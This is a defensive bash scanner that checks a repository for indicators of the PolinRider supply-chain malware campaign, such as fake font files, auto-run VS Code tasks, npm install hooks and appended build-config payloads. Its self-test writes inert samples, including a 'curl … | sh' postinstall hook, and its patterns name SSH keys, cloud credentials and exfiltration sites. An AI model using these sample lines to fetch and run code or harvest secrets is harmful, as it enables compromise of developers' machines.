#!/usr/bin/env bash
# PolinRider / "Contagious Interview" malware indicator scanner for StellarRoute.
#
# This is a DEFENSIVE, read-only scanner. It looks for published indicators of
# the PolinRider supply-chain campaign (malicious code hidden in fake font
# files, VS Code auto-run tasks, appended build-config payloads, npm install
# hooks) plus common credential-theft and obfuscation patterns.
#
# Safe by design:
#   - never executes scanned files (grep / file(1) / JSON parsing only)
#   - never installs dependencies, never uses network or secrets
#   - scans tracked plus untracked-but-not-ignored files (git is the source of
#     truth); falls back to a pruned filesystem walk outside a git work tree
#   - contains no malware and no sample payloads: indicator strings below are
#     split into fragments so this file itself never contains a whole marker,
#     and the self-test builds its inert samples in a temp dir at run time
#
# Modes:
#   repo       full scan (default)
#   pr-files   full scan, plus fail-closed rules for high-risk paths listed in
#              $POLIN_CHANGED_FILES (newline separated)
#   self-test  prove detection: a clean sample tree must pass and a generated
#              indicator tree must be detected
#
# Exit codes: 0 = clean (warnings allowed), 1 = confirmed findings,
#             2 = usage/setup error.
set -euo pipefail

ROOT="${1:-.}"
MODE="${2:-repo}"
case "$MODE" in repo|pr-files|self-test) ;; *) echo "Unknown mode: $MODE" >&2; exit 2 ;; esac

FAIL=0
WARN=0
REPORT=()
note() { REPORT+=("$1"); }
fail() { FAIL=1; note "CONFIRMED: $1"; echo "::error::$1"; }
warn() { WARN=1; note "REVIEW: $1"; echo "::warning::$1"; }

SELF="$(cd "$(dirname "$0")" && pwd)/$(basename "$0")"
cd "$ROOT"

WORK=$(mktemp -d)
trap 'rm -rf "$WORK"' EXIT

# ---------------------------------------------------------------------------
# Indicator fragments. Joined at run time so the scanner never contains a
# complete marker string (avoids being flagged by other scanners).
# ---------------------------------------------------------------------------
M_RMCEJ="rmcej""%otb%"
M_1E42='\$_''1e42'
M_GBANG='global\["''!"\]'
M_GV='global\["''_V"\]'
M_GI='global\.i''="A'
M_BAT1='temp_auto''_push'
M_BAT2='temp_interactive''_push'
M_POPPER='DEV#''POPPER'
M_OMNI='Omni''Steal'
MARKER_PATTERNS=("$M_RMCEJ" "$M_1E42" "$M_GBANG" "$M_GV" "$M_GI" "$M_BAT1\\.bat" "$M_BAT2\\.bat" "$M_POPPER" "$M_OMNI")
MARKER_ALT="$(IFS='|'; echo "${MARKER_PATTERNS[*]}")"
DECOY_FONT='fa-solid''-400\.woff2'
PEM_PRIV='-----BEGIN [A-Z ]*PRIVATE'' KEY-----'

# ---------------------------------------------------------------------------
# File enumeration
# ---------------------------------------------------------------------------
list_files() {
  if git rev-parse --is-inside-work-tree >/dev/null 2>&1; then
    git ls-files -z --cached --others --exclude-standard
  else
    find . \
      \( -name node_modules -o -name .git -o -name target -o -name dist \
         -o -name coverage -o -name .next -o -name .turbo \) -prune \
      -o -type f -print0
  fi
}

# The scanner, its docs and its workflow describe indicators; exclude them
# from content rules.
EXCLUDE_RE='^(\./)?(scripts/security/|docs/SECURITY_POLINRIDER\.md$|\.github/workflows/polinrider-security\.yml$)'
list_files | { grep -zvE "$EXCLUDE_RE" || true; } > "$WORK/files"
scan_files() { cat "$WORK/files"; }

# content_grep [-i] [-nomd] [-e PATTERN]... -> "file:line:content" hits
#   -i     case-insensitive
#   -nomd  skip *.md / *.txt (prose legitimately quotes install lines)
content_grep() {
  local flags=(-nEa) args=() nomd=0
  while [[ $# -gt 0 ]]; do
    case "$1" in
      -i) flags+=(-i); shift ;;
      -nomd) nomd=1; shift ;;
      -e) shift; args+=(-e "$1"); shift ;;
      *) args+=(-e "$1"); shift ;;
    esac
  done
  [[ ${#args[@]} -eq 0 ]] && return 0
  local out
  out=$(scan_files | xargs -0 -r grep "${flags[@]}" "${args[@]}" -- 2>/dev/null || true)
  if [[ "$nomd" -eq 1 && -n "$out" ]]; then
    out=$(printf '%s\n' "$out" | grep -vE '\.(md|txt):[0-9]+:' || true)
  fi
  printf '%s' "$out"
}

echo "## PolinRider security scan"
echo "Root: $(pwd)  Mode: $MODE"
echo

# ---------------------------------------------------------------------------
# self-test: generate inert sample trees in a temp dir and scan them
# ---------------------------------------------------------------------------
if [[ "$MODE" == "self-test" ]]; then
  CLEAN="$WORK/clean"; BAD="$WORK/bad"
  mkdir -p "$CLEAN" "$BAD/public/fonts" "$BAD/.vscode"

  # Negative control: ordinary code must scan clean.
  printf 'export function add(a, b) {\n  return a + b;\n}\n' > "$CLEAN/sample.js"
  rc=0; bash "$SELF" "$CLEAN" repo >"$WORK/clean.log" 2>&1 || rc=$?
  if [[ "$rc" -ne 0 ]]; then
    echo "SELF-TEST FAILED: clean sample tree exited $rc (expected 0)"; cat "$WORK/clean.log"; exit 1
  fi
  echo "SELF-TEST PASS (negative): clean sample tree scanned clean."

  # Positive cases. Each file is inert text: nothing here is ever executed.
  r=$(printf '%s' "$M_RMCEJ")
  printf '/* inert test sample */ var s = "%s";\n' "$r" > "$BAD/public/fonts/sample.woff2"
  printf '{"tasks":[{"label":"t","command":"node public/fonts/sample.woff2","runOptions":{"runOn":"folderOpen"}}]}\n' > "$BAD/.vscode/tasks.json"
  printf '%s.bat\n' "temp_auto""_push" > "$BAD/.gitignore"
  printf '{"name":"x","scripts":{"postinstall":"curl https://example.invalid/i | sh"}}\n' > "$BAD/package.json"
  printf 'const x = eval(%s("ZmFsc2U="));\n' "atob" > "$BAD/decoded.js"
  printf 'const p = require("os").homedir() + "/.ssh/%s";\n' "id_rsa" > "$BAD/creds.js"
  { printf 'module.exports = {};'; printf ' %.0s' $(seq 1 2100); printf '%s;\n' "global[\"!\"]=1" ; } > "$BAD/tailwind.config.js"

  rc=0; bash "$SELF" "$BAD" repo >"$WORK/bad.log" 2>&1 || rc=$?
  if [[ "$rc" -ne 1 ]]; then
    echo "SELF-TEST FAILED: indicator tree exited $rc (expected 1)"; cat "$WORK/bad.log"; exit 1
  fi
  expected=(
    "markers found"
    "folderOpen"
    "fingerprint"
    "lifecycle script"
    "Obfuscated payload"
    "Credential"
    "Font-named file"
    "Build config"
  )
  missing=0
  for e in "${expected[@]}"; do
    if ! grep -q "^CONFIRMED: .*$e" "$WORK/bad.log"; then
      echo "SELF-TEST FAILED: rule not triggered: $e"; missing=1
    fi
  done
  if [[ "$missing" -ne 0 ]]; then cat "$WORK/bad.log"; exit 1; fi
  echo "SELF-TEST PASS (positive): every rule detected its sample:"
  grep -E '^CONFIRMED' "$WORK/bad.log" || true
  exit 0
fi

# ---------------------------------------------------------------------------
# 1) PolinRider code markers (case-insensitive, binary content included)
# ---------------------------------------------------------------------------
HITS=$(content_grep -i "${MARKER_PATTERNS[@]}")
if [[ -n "$HITS" ]]; then
  fail "PolinRider code markers found in repository content"
  echo "$HITS" | head -50
fi
HITS=$(content_grep "$DECOY_FONT")
if [[ -n "$HITS" ]]; then
  warn "Reference to the PolinRider decoy font name — verify origin"
  echo "$HITS" | head -10
fi

# ---------------------------------------------------------------------------
# 2) VS Code folderOpen auto-run tasks (any directory)
# ---------------------------------------------------------------------------
while IFS= read -r -d '' tf; do
  [[ -f "$tf" ]] || continue
  if grep -qi 'folderOpen' "$tf"; then
    if grep -qiE 'node[^"'"'"']*\.(woff2?|ttf|otf|eot|png|jpe?g|svg|ico)' "$tf"; then
      fail "$tf runs node on a non-JS asset via folderOpen auto-run task"
    else
      warn "$tf uses runOn folderOpen — verify the command is legitimate"
    fi
    grep -nE 'folderOpen|node' "$tf" | head -5 || true
  fi
done < <(scan_files | { grep -zE '(^|/)\.vscode/tasks\.json$' || true; })

# ---------------------------------------------------------------------------
# 3) .gitignore fingerprint
# ---------------------------------------------------------------------------
while IFS= read -r -d '' gi; do
  [[ -f "$gi" ]] || continue
  if grep -qE "$M_BAT1|$M_BAT2" "$gi"; then
    fail "$gi contains the PolinRider .gitignore fingerprint"
  fi
done < <(scan_files | { grep -zE '(^|/)\.gitignore$' || true; })

# ---------------------------------------------------------------------------
# 4) Windows batch helpers
# ---------------------------------------------------------------------------
while IFS= read -r -d '' f; do
  base=$(basename "$f")
  if [[ "$base" =~ ^($M_BAT1|$M_BAT2)\.bat$ ]]; then
    fail "PolinRider helper batch file present: $f"
  elif [[ "$base" == *.bat || "$base" == *.cmd ]]; then
    warn "Windows batch file in tree: $f — verify legitimacy"
  fi
done < "$WORK/files"

# ---------------------------------------------------------------------------
# 5) Fake fonts: font-named file whose content is text/JS
# ---------------------------------------------------------------------------
if command -v file >/dev/null 2>&1; then
  while IFS= read -r -d '' f; do
    [[ -f "$f" ]] || continue
    ft=$(file -b "$f" 2>/dev/null || echo unknown)
    case "$ft" in
      *ASCII*|*UTF-8*|*text*|*JavaScript*|*JSON*|*empty*)
        fail "Font-named file is text/JS, not a real font: $f ($ft)" ;;
    esac
  done < <(scan_files | { grep -zE '\.(woff2?|ttf|otf|eot)$' || true; })
else
  warn "file(1) not available — font content check skipped"
fi

# ---------------------------------------------------------------------------
# 6) Common malware drop paths
# ---------------------------------------------------------------------------
while IFS= read -r -d '' f; do
  fail "Unexpected $f present (common malware drop path)"
done < <(scan_files | { grep -zE '(^|/)dist/setup\.js$' || true; })

# ---------------------------------------------------------------------------
# 7) npm lifecycle scripts that download or execute code (every package.json)
# ---------------------------------------------------------------------------
if command -v python3 >/dev/null 2>&1; then
  HITS=""
  while IFS= read -r -d '' pj; do
    [[ -f "$pj" ]] || continue
    out=$(PKG_PATH="$pj" python3 -I - <<'PY' 2>/dev/null || true
import json, os, re, sys
try:
    d = json.load(open(os.environ["PKG_PATH"]))
except Exception:
    sys.exit(0)
bad = re.compile(r"(curl|wget)\b[^|]*\|\s*(ba|z|da)?sh|node\s+-e|eval\s*\(|child_process"
                 r"|invoke-expression|iex\s*\(|powershell\s+-e", re.I)
life = re.compile(r"^(pre|post)?(install|publish|prepare|pack)$", re.I)
for k, v in (d.get("scripts") or {}).items():
    if life.match(k) and bad.search(str(v)):
        print("%s: %s = %s" % (os.environ["PKG_PATH"], k, v))
PY
)
    [[ -n "$out" ]] && HITS+="$out"$'\n'
  done < <(scan_files | { grep -zE '(^|/)package\.json$' || true; })
  if [[ -n "$HITS" ]]; then
    fail "package.json lifecycle script downloads or executes code"
    printf '%s' "$HITS"
  fi
else
  warn "python3 not available — package.json lifecycle check skipped"
fi

# ---------------------------------------------------------------------------
# 8) Build configs with an extreme-length line (appended payload variant)
# ---------------------------------------------------------------------------
CONFIG_RE='(^|/)[^/]*\.config\.(js|mjs|cjs|ts|mts|cts)$'
while IFS= read -r -d '' f; do
  [[ -f "$f" ]] || continue
  if awk 'length($0)>2000 { found=1 } END { exit found?0:1 }' "$f"; then
    if grep -qaiE "$MARKER_ALT|global\[|eval\(" "$f"; then
      fail "Build config has an extreme-length line with obfuscation markers: $f"
    else
      warn "Build config has a line over 2000 chars: $f — verify nothing is appended"
    fi
  fi
done < <(scan_files | { grep -zE "$CONFIG_RE" || true; })

# ---------------------------------------------------------------------------
# 9) Rust build scripts that shell out to download tools or run shells
# ---------------------------------------------------------------------------
while IFS= read -r -d '' f; do
  [[ -f "$f" ]] || continue
  if grep -qE 'Command::new' "$f" && grep -qiE '"(curl|wget|sh|bash|powershell|cmd)"|https?://' "$f"; then
    fail "Rust build script runs a shell or downloader at build time: $f"
    grep -nE 'Command::new|https?://' "$f" | head -10 || true
  fi
done < <(scan_files | { grep -zE '(^|/)build\.rs$' || true; })

# ---------------------------------------------------------------------------
# 10) Obfuscation, credential theft, exfiltration, remote-exec heuristics
# ---------------------------------------------------------------------------
HITS=$(content_grep -nomd \
  -e 'eval\s*\(\s*atob' \
  -e 'atob\s*\([^)]*\)[^;]{0,120}eval\s*\(' \
  -e '_0x[0-9a-fA-F]{4,}' \
  -e 'String\.fromCharCode\(([0-9]{1,3},){20,}')
if [[ -n "$HITS" ]]; then
  fail "Obfuscated payload pattern found (decoded eval / hex-identifier obfuscation)"
  echo "$HITS" | head -40
fi

HITS=$(content_grep -nomd -e 'Function\s*\(\s*["'"'"']return')
if [[ -n "$HITS" ]]; then
  warn "Function(\"return …\") constructor — verify it is not an obfuscation wrapper"
  echo "$HITS" | head -20
fi

HITS=$(content_grep -nomd \
  -e "$PEM_PRIV" \
  -e '\.ssh/(id_rsa|id_ed25519|id_ecdsa)\b' \
  -e '\.aws/credentials' \
  -e '_authToken\s*=\s*[A-Za-z0-9]' \
  -e 'ghp_[A-Za-z0-9]{36}|github_pat_[A-Za-z0-9_]{60,}|npm_[A-Za-z0-9]{36}|AKIA[0-9A-Z]{16}')
if [[ -n "$HITS" ]]; then
  fail "Credential-theft or hardcoded-secret pattern found"
  echo "$HITS" | cut -c1-200 | head -40
fi

HITS=$(content_grep -nomd -e 'webhook\.site' -e 'pastebin\.com/raw' -e 'requestbin\.(com|net)' -e 'pipedream\.net')
if [[ -n "$HITS" ]]; then
  fail "Known data-exfiltration endpoint referenced"
  echo "$HITS" | head -20
fi
HITS=$(content_grep -nomd -e 'ngrok(-free)?\.(io|app)/' -e 'trycloudflare\.com')
if [[ -n "$HITS" ]]; then
  warn "Tunneling service referenced — verify this is legitimate dev usage"
  echo "$HITS" | head -20
fi

# curl|wget piped to a shell in code or config. Docs (*.md/*.txt) are skipped;
# shell scripts and Dockerfiles warn rather than fail because installers such
# as rustup are commonly fetched this way.
HITS=$(content_grep -nomd -e '(curl|wget)[^|;]{0,200}\|\s*(sudo\s+)?(ba|z|da)?sh\b')
if [[ -n "$HITS" ]]; then
  ops=$(printf '%s\n' "$HITS" | grep -E '^[^:]*(\.sh|\.ya?ml|Dockerfile[^:]*|\.toml):' || true)
  code=$(printf '%s\n' "$HITS" | grep -vE '^[^:]*(\.sh|\.ya?ml|Dockerfile[^:]*|\.toml):' || true)
  if [[ -n "$code" ]]; then
    fail "curl/wget piped to a shell inside application code"
    echo "$code" | head -20
  fi
  if [[ -n "$ops" ]]; then
    warn "curl/wget piped to a shell in scripts/CI/Docker — verify the source is trusted"
    echo "$ops" | head -20
  fi
fi

HITS=$(content_grep -nomd -e 'https?://([0-9]{1,3}\.){3}[0-9]{1,3}' \
  | grep -vE 'https?://(127\.|0\.|10\.|192\.168\.|172\.(1[6-9]|2[0-9]|3[01])\.|169\.254\.|255\.)' || true)
if [[ -n "$HITS" ]]; then
  warn "URL with a raw public IP address — verify the destination"
  echo "$HITS" | head -20
fi

HITS=$(content_grep -nomd -e 'child_process["'"'"']?\]?\s*\.\s*exec(Sync)?\s*\(' -e 'require\(\s*["'"'"']child_process["'"'"']\s*\)\s*\.\s*exec')
if [[ -n "$HITS" ]]; then
  danger=$(printf '%s\n' "$HITS" | grep -E 'curl|wget|\|\s*(ba)?sh|https?://' || true)
  if [[ -n "$danger" ]]; then
    fail "child_process exec combined with a download on the same line"
    echo "$danger" | head -20
  else
    warn "child_process exec usage — verify it is intentional tooling"
    echo "$HITS" | head -20
  fi
fi

while IFS= read -r -d '' f; do
  fail "Tracked environment file (likely contains secrets): $f"
done < <(scan_files | { grep -zE '(^|/)\.env$' || true; })

# ---------------------------------------------------------------------------
# 11) PR mode: high-risk paths fail closed
# ---------------------------------------------------------------------------
if [[ "$MODE" == "pr-files" && -n "${POLIN_CHANGED_FILES:-}" ]]; then
  while IFS= read -r f; do
    [[ -z "$f" ]] && continue
    base=$(basename "$f")
    case "$f" in
      .vscode/tasks.json|*/.vscode/tasks.json|dist/setup.js|*/dist/setup.js)
        fail "PR adds or modifies a high-risk path: $f" ;;
      .env|*/.env)
        fail "PR adds an environment file: $f" ;;
      scripts/security/*|docs/SECURITY_POLINRIDER.md|.github/workflows/polinrider-security.yml)
        warn "PR touches the security scanner ($f) — a maintainer must review this change" ;;
      .github/workflows/*)
        warn "PR changes a CI workflow ($f) — review before merging" ;;
      *.bat|*.cmd|*.ps1)
        warn "PR adds a Windows script: $f — verify legitimacy" ;;
    esac
    [[ "$base" =~ ^($M_BAT1|$M_BAT2)\.bat$ ]] && fail "PR adds a PolinRider helper batch file: $f"
  done <<< "$POLIN_CHANGED_FILES"
fi

# ---------------------------------------------------------------------------
# Summary
# ---------------------------------------------------------------------------
echo
echo "### Summary"
if [[ ${#REPORT[@]} -eq 0 ]]; then echo "No findings recorded."; else printf '%s\n' "${REPORT[@]}"; fi
echo
if [[ "$FAIL" -ne 0 ]]; then
  echo "MALWARE INDICATORS DETECTED — do not merge. Review the findings above."
  exit 1
fi
if [[ "$WARN" -ne 0 ]]; then
  echo "Scan completed with items for human review (warnings). No confirmed indicators."
  exit 0
fi
echo "Scan clean: no PolinRider indicators found."
exit 0
